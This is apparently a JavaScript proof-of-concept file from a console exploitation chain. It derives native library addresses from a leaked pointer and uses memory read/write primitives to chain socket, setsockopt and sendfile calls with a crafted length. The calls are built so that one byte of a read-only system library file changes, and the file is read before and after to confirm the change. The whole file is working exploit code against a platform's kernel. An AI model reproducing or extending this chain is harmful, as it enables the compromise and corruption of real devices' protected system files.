// Minimal-shift calibration in an sf_buf-backed page:
// sendfile libSceAgc.sprx, N=0x15ffe -> target file offset 0x5ffe
// (page 0x5000, second-to-last byte). Only 0x5ffe should change.
const SF_N = 0x15ffe;

function poc_run() {
  const lkbase = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lkbase + rva;
  const str = (s) => {
    const p = malloc(s.length + 1);
    for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff);
    write8(p + s.length, 0);
    return p;
  };
  const before = malloc(0x1000), after = malloc(0x1000), drain = malloc(0x4000);
  const saBind = malloc(16);
  write8(saBind + 0, 16); write8(saBind + 1, 2); write8(saBind + 2, 0); write8(saBind + 3, 0);
  write32(saBind + 4, 0x0100007f);
  const saOut = malloc(16); for (let i = 0; i < 16; i++) write8(saOut + i, 0);
  const salen = malloc(4); write32(salen, 16);
  const oob = malloc(1); write8(oob, 0x41);
  const sbytes = malloc(8); write32(sbytes, 0); write32(sbytes + 4, 0);
  const sndbuf = malloc(4); write32(sndbuf, SF_N + 0x10000);
  const rcvbuf = malloc(4); write32(rcvbuf, 0x10000);

  const socket = S(0x1bb10), bind = S(0x1d210), listen = S(0x1b710), getsockname = S(0x1d3f0);
  const connect = S(0x1cbe0), accept = S(0x1b430), close = S(0x1c500);
  const setsockopt = S(0x1c420), open = S(0x1bed0), read = S(0x1b8d0), lseek = S(0x1cf50);
  const sendto = S(0x1d970), sendfile = S(0x1da50), recvfrom = S(0x1cd70);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'b0', addr: before, length: 64 },
    { tag: 'b_e', addr: before + 0xfc0, length: 64 },
    { tag: 'a0', addr: after, length: 64 },
    { tag: 'a_e', addr: after + 0xfc0, length: 64 },
    { tag: 'sbytes', addr: sbytes, length: 8 },
  ];

  const calls = [
    { address: socket, args: [2, 1, 0], tag: 'socket_srv' },
    { address: bind, args: [5, saBind, 16], tag: 'bind0' },
    { address: listen, args: [5, 1], tag: 'listen' },
    { address: getsockname, args: [5, saOut, salen], tag: 'getsockname' },
    { address: socket, args: [2, 1, 0], tag: 'socket_cli' },
    { address: connect, args: [8, saOut, 16], tag: 'connect' },
    { address: accept, args: [5, 0, 0], tag: 'accept' },
    { address: open, args: [str('/RY4BD8rpuW/common/lib/libSceAgc.sprx'), 0, 0], tag: 'f_agc' },
    { address: setsockopt, args: [8, 0xffff, 0x1001, sndbuf, 4], tag: 'sndbuf' },
    { address: setsockopt, args: [9, 0xffff, 0x1002, rcvbuf, 4], tag: 'rcvbuf' },
    { address: lseek, args: [10, 0x5000, 0], tag: 'l_b' },
    { address: read, args: [10, before, 0x1000], tag: 'r_b' },
    { address: sendfile, args: [10, 8, 0, SF_N, 0, sbytes], stack_args: [0], tag: 'sendfile' },
    { address: sendto, args: [8, oob, 1, 1, 0, 0], tag: 'send_oob' },
    { address: close, args: [8], tag: 'close_cli' },
  ];
  for (let i = 0; i < 7; i++)
    calls.push({ address: recvfrom, args: [9, drain, 0x4000, 0, 0, 0], tag: 'drain' + i });
  calls.push(
    { address: lseek, args: [10, 0x5000, 0], tag: 'l_a' },
    { address: read, args: [10, after, 0x1000], tag: 'r_a' },
  );
  return calls;
}
